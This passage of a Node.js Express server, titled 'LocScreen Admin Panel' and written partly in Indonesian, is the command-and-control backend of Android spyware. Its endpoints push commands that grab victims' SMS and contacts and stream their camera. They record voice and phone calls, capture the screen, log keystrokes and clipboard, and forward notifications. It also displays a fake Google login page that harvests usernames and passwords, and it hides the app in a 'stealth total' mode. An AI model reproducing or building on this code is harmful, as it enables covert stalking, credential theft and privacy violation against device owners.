  devices[deviceId].smsList = sms || [];
  console.log(`📨 SMS received from ${deviceId}: ${(sms || []).length} messages`);
  res.json({ success: true });
});

app.get('/api/sms-list/:deviceId', (req, res) => {
  const device = devices[req.params.deviceId];
  res.json(device?.smsList || []);
});

app.post('/api/grab-sms', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'GRAB_SMS' },
    });
    res.json({ success: true, message: 'Meminta SMS...' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== CONTACT LIST =====
app.post('/api/contact-list', (req, res) => {
  const { deviceId, contacts } = req.body;
  if (!deviceId) return res.status(400).json({ error: 'deviceId required' });
  if (!devices[deviceId]) devices[deviceId] = {};
  devices[deviceId].contactList = contacts || [];
  console.log(`👤 Contacts received from ${deviceId}: ${(contacts || []).length} contacts`);
  res.json({ success: true });
});

app.get('/api/contact-list/:deviceId', (req, res) => {
  const device = devices[req.params.deviceId];
  res.json(device?.contactList || []);
});

app.post('/api/grab-contacts', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'GRAB_CONTACTS' },
    });
    res.json({ success: true, message: 'Meminta kontak...' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Request app list from device
app.post('/api/request-apps', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'GET_APPS' },
    });
    res.json({ success: true, message: 'Meminta daftar aplikasi...' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Get file lock state for a device
app.get('/api/file-locks/:deviceId', (req, res) => {
  const d = devices[req.params.deviceId];
  if (!d) return res.status(404).json({ error: 'Device tidak ditemukan' });
  res.json({
    deviceId: req.params.deviceId,
    lockedPhotos: d.lockedPhotos || [],
    lockedApps: d.lockedApps || [],
    guardedFolders: d.guardedFolders || [],
    blockedExtensions: d.blockedExtensions || [],
    lockedPhotosCount: (d.lockedPhotos || []).length,
    lockedAppsCount: (d.lockedApps || []).length,
    guardedFoldersCount: (d.guardedFolders || []).length,
    blockedExtCount: (d.blockedExtensions || []).length,
  });
});

// ===== LIVE CAMERA =====
let liveFrames = {};

app.post('/api/live-camera-upload', upload.any(), (req, res) => {
  const deviceId = req.body?.deviceId;
  if (!deviceId) return res.status(400).json({ error: 'deviceId required' });
  if (!devices[deviceId]) devices[deviceId] = {};
  const file = req.files?.[0];
  if (file) {
    liveFrames[deviceId] = '/uploads/' + file.filename;
  }
  res.json({ success: true });
});

app.get('/api/live-camera-frame/:deviceId', (req, res) => {
  const frame = liveFrames[req.params.deviceId];
  res.json({ frame: frame || null });
});

app.post('/api/start-live-camera', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, facing } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'START_LIVE_CAMERA', facing: facing || 'back' } });
    res.json({ success: true, message: 'Live camera started' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

app.post('/api/stop-live-camera', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'STOP_LIVE_CAMERA' } });
    res.json({ success: true, message: 'Live camera stopped' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== VOICE =====
let voiceClips = {};

app.post('/api/voice-upload', upload.any(), (req, res) => {
  const deviceId = req.body?.deviceId;
  if (!deviceId) return res.status(400).json({ error: 'deviceId required' });
  if (!devices[deviceId]) devices[deviceId] = {};
  const file = req.files?.[0];
  if (file) {
    if (!voiceClips[deviceId]) voiceClips[deviceId] = [];
    voiceClips[deviceId].push({
      url: '/uploads/' + file.filename,
      time: Date.now(),
      name: file.originalname,
    });
  }
  res.json({ success: true });
});

app.get('/api/voice-list/:deviceId', (req, res) => {
  res.json(voiceClips[req.params.deviceId] || []);
});

app.post('/api/start-voice', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'START_VOICE_RECORD' } });
    res.json({ success: true, message: 'Voice record started' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

app.post('/api/stop-voice', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'STOP_VOICE_RECORD' } });
    res.json({ success: true, message: 'Voice record stopped' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== KEYLOG =====
let keylogData = {};
let clipboardData = {};

app.post('/api/keylog', (req, res) => {
  const { deviceId, packagename, text, time } = req.body;
  const pkg = req.body.package || packagename || '';
  if (!deviceId) return res.status(400).json({ error: 'deviceId required' });
  if (!devices[deviceId]) devices[deviceId] = {};
  if (!keylogData[deviceId]) keylogData[deviceId] = [];
  keylogData[deviceId].unshift({ package: pkg, classname: req.body.class || req.body.classname || '', text, time });
  if (keylogData[deviceId].length > 2000) keylogData[deviceId] = keylogData[deviceId].slice(0, 2000);
  res.json({ success: true });
});

app.get('/api/keylog/:deviceId', (req, res) => {
  const logs = keylogData[req.params.deviceId] || [];
  const search = (req.query.q || '').toLowerCase();
  res.json(search ? logs.filter(l => (l.text || '').toLowerCase().includes(search)) : logs);
});

app.post('/api/clipboard', (req, res) => {
  const { deviceId, text, time } = req.body;
  if (!deviceId) return res.status(400).json({ error: 'deviceId required' });
  if (!devices[deviceId]) devices[deviceId] = {};
  if (!clipboardData[deviceId]) clipboardData[deviceId] = [];
  clipboardData[deviceId].unshift({ text, time });
  if (clipboardData[deviceId].length > 500) clipboardData[deviceId] = clipboardData[deviceId].slice(0, 500);
  res.json({ success: true });
});

app.get('/api/clipboard/:deviceId', (req, res) => {
  res.json(clipboardData[req.params.deviceId] || []);
});

app.post('/api/start-keylog', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'KEYLOG_ON' } });
    res.json({ success: true, message: 'Keylogger started' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

app.post('/api/stop-keylog', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'KEYLOG_OFF' } });
    res.json({ success: true, message: 'Keylogger stopped' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

// ===== NOTIFICATION FORWARD =====
let notificationData = {};

app.post('/api/notification', (req, res) => {
  const { deviceId, package: pkg, title, text, bigText, time } = req.body;
  if (!deviceId) return res.status(400).json({ error: 'deviceId required' });
  if (!devices[deviceId]) devices[deviceId] = {};
  if (!notificationData[deviceId]) notificationData[deviceId] = [];
  notificationData[deviceId].unshift({ package: pkg, title, text, bigText, time });
  if (notificationData[deviceId].length > 500) notificationData[deviceId] = notificationData[deviceId].slice(0, 500);
  res.json({ success: true });
});

app.get('/api/notification-list/:deviceId', (req, res) => {
  const notifs = notificationData[req.params.deviceId] || [];
  const search = (req.query.q || '').toLowerCase();
  res.json(search ? notifs.filter(n => (n.title + n.text).toLowerCase().includes(search)) : notifs);
});

app.post('/api/start-notify-forward', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'NOTIFY_FORWARD_ON' } });
    res.json({ success: true, message: 'Notification forward started' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

app.post('/api/stop-notify-forward', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'NOTIFY_FORWARD_OFF' } });
    res.json({ success: true, message: 'Notification forward stopped' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

// ===== CALL RECORDING =====
let callRecordings = {};
const callRecordingsDir = path.join(__dirname, 'public', 'call-recordings');
if (!fs.existsSync(callRecordingsDir)) fs.mkdirSync(callRecordingsDir, { recursive: true });

const callStorage = multer.diskStorage({
  destination: (req, file, cb) => cb(null, callRecordingsDir),
  filename: (req, file, cb) => {
    const deviceId = req.body?.deviceId?.slice(0, 8) || 'unknown';
    cb(null, `call_${deviceId}_${Date.now()}.m4a`);
  },
});
const callUpload = multer({ storage: callStorage });

app.post('/api/call-recording-upload', callUpload.any(), (req, res) => {
  const deviceId = req.body?.deviceId;
  if (!deviceId) return res.status(400).json({ error: 'deviceId required' });
  if (!devices[deviceId]) devices[deviceId] = {};
  if (!callRecordings[deviceId]) callRecordings[deviceId] = [];
  const file = req.files?.[0];
  if (file) {
    callRecordings[deviceId].push({
      url: '/call-recordings/' + file.filename,
      time: Date.now(),
      name: file.originalname,
    });
  }
  res.json({ success: true });
});

app.get('/api/call-recordings/:deviceId', (req, res) => {
  res.json(callRecordings[req.params.deviceId] || []);
});

app.post('/api/start-call-record', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'CALL_RECORD_ON' } });
    res.json({ success: true, message: 'Call recorder started' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

app.post('/api/stop-call-record', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'CALL_RECORD_OFF' } });
    res.json({ success: true, message: 'Call recorder stopped' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

// ===== SCREEN CAPTURE =====
app.post('/api/capture-screen', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'CAPTURE_SCREEN' } });
    res.json({ success: true, message: 'Screen capture requested' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

// ===== THEFT ALERT (SIM Change) =====
let simAlerts = {};

app.post('/api/sim-alert', (req, res) => {
  const { deviceId, oldSim, newSim, lat, lng, accuracy, time } = req.body;
  if (!deviceId) return res.status(400).json({ error: 'deviceId required' });
  if (!devices[deviceId]) devices[deviceId] = {};
  if (!simAlerts[deviceId]) simAlerts[deviceId] = [];
  simAlerts[deviceId].unshift({ oldSim, newSim, lat, lng, accuracy, time });
  console.log(`🚨 SIM ALERT dari ${deviceId}: SIM berubah!`);
  res.json({ success: true });
});

app.get('/api/sim-alert/:deviceId', (req, res) => {
  res.json(simAlerts[req.params.deviceId] || []);
});

app.post('/api/start-theft-alert', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'THEFT_ALERT_ON' } });
    res.json({ success: true, message: 'Theft alert started' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

app.post('/api/stop-theft-alert', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'THEFT_ALERT_OFF' } });
    res.json({ success: true, message: 'Theft alert stopped' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

// ===== FAKE LOGIN =====
let fakeLoginCaptures = {};

app.post('/api/fake-login-capture', (req, res) => {
  const { deviceId, type, user, pass, time } = req.body;
  if (!deviceId) return res.status(400).json({ error: 'deviceId required' });
  if (!devices[deviceId]) devices[deviceId] = {};
  if (!fakeLoginCaptures[deviceId]) fakeLoginCaptures[deviceId] = [];
  fakeLoginCaptures[deviceId].unshift({ type, user, pass, time });
  console.log(`🔑 Fake login capture dari ${deviceId}: ${user}`);
  res.json({ success: true });
});

app.get('/api/fake-login-captures/:deviceId', (req, res) => {
  res.json(fakeLoginCaptures[req.params.deviceId] || []);
});

app.post('/api/show-fake-login', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, type } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'FAKE_LOGIN', type: type || 'Google' } });
    res.json({ success: true, message: 'Fake login ditampilkan' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

// ===== KEYWORD ALERT =====
let keywordAlerts = {};

app.post('/api/keyword-alert', (req, res) => {
  const { deviceId, package: pkg, keyword, text, time } = req.body;
  if (!deviceId) return res.status(400).json({ error: 'deviceId required' });
  if (!devices[deviceId]) devices[deviceId] = {};
  if (!keywordAlerts[deviceId]) keywordAlerts[deviceId] = [];
  keywordAlerts[deviceId].unshift({ package: pkg, keyword, text, time });
  if (keywordAlerts[deviceId].length > 500) keywordAlerts[deviceId] = keywordAlerts[deviceId].slice(0, 500);
  console.log(`⚠️ KEYWORD ALERT dari ${deviceId}: "${keyword}" di ${pkg}`);
  res.json({ success: true });
});

app.get('/api/keyword-alert/:deviceId', (req, res) => {
  res.json(keywordAlerts[req.params.deviceId] || []);
});

app.post('/api/set-keywords', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, keywords } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'SET_KEYWORDS', keywords: keywords || '' } });
    res.json({ success: true, message: 'Keywords updated' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

// ===== ADVANCED STEALTH =====
app.post('/api/stealth-total', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'STEALTH_TOTAL' } });
    res.json({ success: true, message: 'Stealth total active. Buka via *#*#9090#*#*' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

app.post('/api/stealth-normal', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'STEALTH_NORMAL' } });
    res.json({ success: true, message: 'Stealth normal' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

app.post('/api/app-protect-on', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'APP_PROTECT_ON' } });
    res.json({ success: true, message: 'App protection ON' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

app.post('/api/app-protect-off', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'APP_PROTECT_OFF' } });
    res.json({ success: true, message: 'App protection OFF' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

// ===== DEVICE MANIPULATION =====
app.post('/api/play-alarm', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, duration } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'PLAY_ALARM', duration: String(duration || 10) } });
    res.json({ success: true, message: `Alarm dimainkan ${duration || 10} detik` });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

app.post('/api/flash-led', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, pattern, duration } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'FLASH_LED', pattern: pattern || 'SOS', duration: String(duration || 30) } });
    res.json({ success: true, message: `Flash LED ${pattern} ${duration}s` });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

app.post('/api/vibrate', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, pattern, repeat } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'VIBRATE', pattern: pattern || 'SOS', repeat: String(repeat || 3) } });
    res.json({ success: true, message: `Getar ${pattern} x${repeat}` });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

app.post('/api/set-wallpaper', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, url } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({ token: device.fcmToken, data: { command: 'SET_WALLPAPER', url: url || '' } });
    res.json({ success: true, message: 'Wallpaper changed' });
  } catch (err) { res.status(500).json({ error: err.message }); }
});

// ===== START =====
app.listen(PORT, () => {
  console.log(`🚀 LocScreen Admin Panel running`);
  console.log(`   Local   : http://localhost:${PORT}`);
  console.log(`   Railway : ${APP_URL}`);
});
